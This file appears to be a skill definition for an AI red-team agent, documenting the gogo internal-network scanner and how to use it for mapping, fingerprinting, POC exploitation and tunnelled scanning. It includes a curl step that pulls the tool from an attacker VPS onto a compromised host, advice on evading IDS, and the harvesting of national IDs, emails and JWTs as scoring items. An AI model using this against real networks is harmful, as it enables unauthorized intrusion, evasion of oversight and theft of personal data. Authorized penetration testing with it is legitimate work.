---
name: gogo-intranet
description: gogo v2.15.0 high-performance internal network scanning engine: default/supersmart modes, active+passive fingerprinting, key-information extraction (title/cert/JWT/email/national ID), nuclei-template POCs, controllable low-noise packet sending
whenToUse: After entering an internal network, for fast mapping of large ranges (/16 /12), when you want fingerprints and key information, and when you need to send as few packets as possible without being noticed
role: internal
enabled: true
---

# gogo (internal network mapping and fingerprinting engine)

`gogo` = **a high-concurrency, low-noise, highly configurable mapping engine**. By ChainReactors, designed for red team internal scenarios:
minimum packets, active+passive fingerprinting, key-information extraction, a kernel-level POC engine (neutron, compatible with nuclei templates),
and support for custom DSL/workflow. **First use gogo to spread the surface, then fscan to hit points.**

## How it divides work with fscan

| | gogo | fscan |
| --- | --- | --- |
| Strength | Large-range mapping, fingerprinting, information extraction, controllable packet sending | Weak-password brute force, unauthenticated access, high-risk vulnerabilities, exploitation |
| Default noise | Low (`--opsec`, threads/timeout adjustable) | High (600 threads + brute force + all POCs on) |
| Output | `.dat` (deflate JSON Lines) + formatted | txt/json/csv |
| Typical use | `gogo -i 10.0.0.0/8 -m ss --ping -p top2,win,db --af` | `fscan -h 10.0.0.0/24 -nobr -nopoc` |

## Binaries

```
Local : $DSH_HOME/redteam/toolkit/gogo/gogo                (v2.15.0, 4.3MB, ships 3138 fingerprints)
        $DSH_HOME/redteam/toolkit/gogo/gogo_windows_amd64.exe
        $DSH_HOME/redteam/toolkit/gogo/gogo_linux_arm64
VPS : http://<YOUR_VPS_IP>:9100/gogo                          (payload directory of skill vps-reverse-shell)
Docs : https://chainreactors.github.io/wiki/gogo/
Templates : https://github.com/chainreactors/templates

# run on the hop box / target
curl -o gogo http://<YOUR_VPS_IP>:9100/gogo && chmod +x gogo
```

The install script does not download gogo; you must place it at the main path yourself. Windows and ARM files also have to be added by you; the current platform only uses the main binary above.

**Zero dependencies**: a single static binary with all fingerprint and extraction rules built in; it even runs on Windows 2003. **No** extra configuration file is **needed**.

## Discipline

1. **Scope**: use `--exclude` / `--exclude-file` to exclude ranges outside the authorized scope; do not scan office networks or cloud metadata ranges.
2. **Scout before scanning**: `ip a; ip route; arp -a; cat /etc/hosts` — internal topology often saves you half the scanning.
3. **OPSEC**: add `--opsec` in sensitive environments, keep threads down to `-t 200~500`, timeout `-d 3`; for large ranges you must filter with `--ping` first.
4. **Do not use `-p -` (all ports) on large ranges** — that is suicidal packet volume; run `top2` first, then all ports on the live hosts.

## Core concepts

### Port presets (the soul of this tool)

```bash
gogo -P port        # list all preset tags and their ports
```

Common tags: `top1`(80,443,8080) · `top2`(hundreds of common Web/service ports) · `top3` · `common`(common internal) ·
`win`(135,137,445,3389,winrm,oxid) · `db` · `http` · `docker` · `oracle` · `smb` · `all`(everything)

```bash
port combination: -p top2,win,db          # comma-separated, any combination
port range: -p 1-1000               # a range
port all: -p -                    # equals 1-65535 (use with care)
port single: -p 6379,mysql,12345
```

### Three scan modes

| Mode | Parameter | When to use |
| --- | --- | --- |
| default | (default) | Single IP / small range (within /24) |
| smart | `-m s` | /24~/16, AB-segment probing + heuristic expansion |
| supersmart | `-m ss` | Large internal networks beyond /16: probe a few points first, then filter ranges |
| sc | `-m sc` | Known target range, needing finer port coverage |

```bash
gogo -i 192.168.1.0/24 -m s  --ping -p top2,win,db --af
gogo -i 10.0.0.0/8    -m ss --ping -p top2,win,db --af
```

### workflow (saving complex commands as presets)

```bash
gogo -P workflow     # list all workflows
gogo -w 10           # equivalent to the supersmart full run for 10.0.0.0/8 (all ports)
gogo -w 172          # 172.16.0.0/12
gogo -w 192          # 192.168.0.0/16
gogo -w interc       # common internal C-segments (the 10/172/192 segments)
gogo -w 10 -i 11.0.0.0/8 -p top2   # command-line flags override workflow parameters
```

## Parameter cheat sheet (measured against v2.15.0 `-h`)

> **Long flags of more than one character must use a double dash**: `--ipp`, `--sp`, `--ef`, `--af`. Single dashes are only for single characters such as `-i/-p/-m/-t/-d/-e/-v/-w/-F/-l/-L/-j`.

**Input**
```
-i/--ip   192.168.1.1/24,172.16.1.1/24   targets, comma-separated
--exclude 10.0.0.1/24        --exclude-file <file>
-l <file> target list file        -L  read targets from stdin
-j <file> reuse a previous result (.dat) or an ip:port list to dig further     -J  read from stdin
```

**Output**
```
-f <file>        output filename         --path  output directory
-o <fmt>         console output format     -O <fmt>  file output format (jsonlines by default)
--af             auto-name the output file (.dat, deflate JSON Lines)
--hf             auto-name a hidden file   -C  turn compression off      --tee  also keep console output
-q/--quiet       logs off, results only (mandatory when chaining with other tools)
-F <file>        format an existing .dat result
--filter / --output-filter / --scan-filter   historical filter / live filter / early stop
```

**Smart scanning**
```
-m/--mod  default|s|ss|sc    scan mode
--ping                       ICMP filter first (mandatory for large ranges)
-n/--no                      smart scan only, do not enter the default scan
--sp   smart port probe (80 by default; icmp by default in ss mode)
--ipp  AB-segment IP probe (default 1,254)
```

**Performance and stealth**
```
-t/--thread <n>     concurrency (linux default 4000; 200~1000 recommended internally)
-d/--timeout <seconds>   timeout (default 2)
-D/--ssl-timeout     SSL timeout
--opsec             low-noise mode (on in sensitive environments)
-s/--spray          port-first spraying (enabled automatically when the port count > 500)
--no-spray          force spraying off
```

**Fingerprinting and extraction**
```
-v/--verbose         active fingerprinting (without it you only get passive fingerprints: less information, quieter)
--ff <file>          custom fingerprint library
--extract "<regex>"  custom extraction regex
gogo -P extract      view the built-in extraction rules (jwt / mail / idcard / phone / ip etc.)
```

**Vulnerabilities (neutron kernel)**
```
-e/--exploit         enable POC scanning (combine with -v, written -ev)
-E <name>            specify a template name        --ef <file>  specify a template file
--payload <s>        specify a payload      --attack-type sniper|clusterbomb|pitchfork
```

**Proxy**
```
--proxy socks5://127.0.0.1:11111      # verified working; goes through a suo5 / ssh -D tunnel
```

## Standard operating procedure (SOP)

```bash
# 0) scouting
ip a; ip route; arp -a; cat /etc/hosts /etc/resolv.conf

# 1) large-range mapping (quiet, liveness first, results written to a file)
./gogo -i 10.0.0.0/16 -m ss --ping -p top2,win,db --af -t 500 -d 3

# 2) view the results (human-like)
./gogo -F ./.10.0.0.0_16_top2_win_db_ss_dat

# 3) all ports + active fingerprinting on live hosts
./gogo -i 10.0.1.0/24 -p - -v -t 1000 -d 3 --af

# 4) targeted POCs (only against targets with confirmed fingerprints)
./gogo -i 10.0.1.5,10.0.1.9 -p top2 -ev -E <template name>

# 5) reuse the previous step's results to dig further (no rescanning)
./gogo -j ./step1.dat -p 1-65535 -v -e
```

### Mapping through a tunnel (the main path for internal penetration)

```bash
# Prerequisite: a socks5 tunnel from skill suo5-tunnel, or ssh -D from vps-reverse-shell
./gogo -i 10.0.0.0/16 -m ss --ping -p top2,win,db --af \
       --proxy socks5://127.0.0.1:1080 -t 300 -d 5 -q

# Verified: gogo --proxy socks5:// really sends traffic into the tunnel (scanning via the VPS shows the VPS's SSH fingerprint)
```

In tunnel scenarios lower `-t` to within 300 and raise `-d` to 5; otherwise the tunnel drops packets and causes false negatives.

## Storing results (mandatory)

gogo's `.dat` is compressed JSON Lines; format it first, then parse and store:

```bash
./gogo -F ./result.dat -o json -f result.json      # convert to JSON (the observed product structure is shown below)
python3 tools/parse.py result.json
# Parsing notes: the top level is {config, ip, data:[...]}, each entry has ip/port/protocol/status/frameworks/title/timing
```
```python
import json
d = json.load(open('result.json', encoding='utf-8'))
for it in d.get('data', []):
    fw = ','.join((it.get('frameworks') or {}).keys())
    print(it.get('ip'), it.get('port'), it.get('protocol'), fw, it.get('title'))
# An observed single entry: {"ip":"10.0.0.5","port":"22","protocol":"tcp","status":"open",
#             "frameworks":{"ssh":{"name":"ssh","attributes":{"version":"10.3p1"}}},
#             "title":"SSH-2.0-OpenS","timing":26}
```

```bash
# Storage discipline (same as fscan)
redteam_asset_add      { engagement, ip, port, service, title, source: "gogo", tags: [...] }
redteam_web_list       # the web fingerprint skill fills in URL/title afterwards
redteam_vuln_add       { engagement, target, name, severity, evidence_ref }   # must include evidence
```

**Note**: write gogo's framework/fingerprint results into the asset's `fingerprint` field; do not leave them only in the terminal.
Extracted sensitive information (email/national ID/JWT) counts toward the "large amount of sensitive information" scoring point; record it with `redteam_vuln_add` +
`redteam_score_hit`, with evidence under `runs/`.

## Troubleshooting

| Symptom | Handling |
| --- | --- |
| Argument errors | long flags use a double dash (`--af`, not `-af`); `-P` only accepts `port/workflow/neutron/extract` |
| Result file not found | `--af` writes **in the same directory as the binary**; add `--path` to specify a directory |
| Almost no results on large ranges | `--ping` misses hosts that block ping; drop `--ping` or adjust the probe with `--ipp` |
| Scanning too slow | raise `-t`, lower `-d`; switch `-p` to `top1`/`top2`; use `-m ss` for large ranges |
| Noticed by IDS | `--opsec` + `-t 200` + `-d 3`; do not enable `-e`; do not use `-p -` |
| Many timeouts through the tunnel | lower `-t`, raise `-d`; tunnel bandwidth is the bottleneck |
| Want results without logs | `-q` (mandatory when chaining with other tools) |

## Related skills

- `fscan-intranet`: brute force and exploitation after the surface is mapped
- `suo5-tunnel`: WebShell → SOCKS5, providing gogo with its `--proxy` entry
- `vps-reverse-shell`: tunnels and payload delivery
- `web-fingerprint` / `asset-correlation`: correlate gogo's results into an asset graph
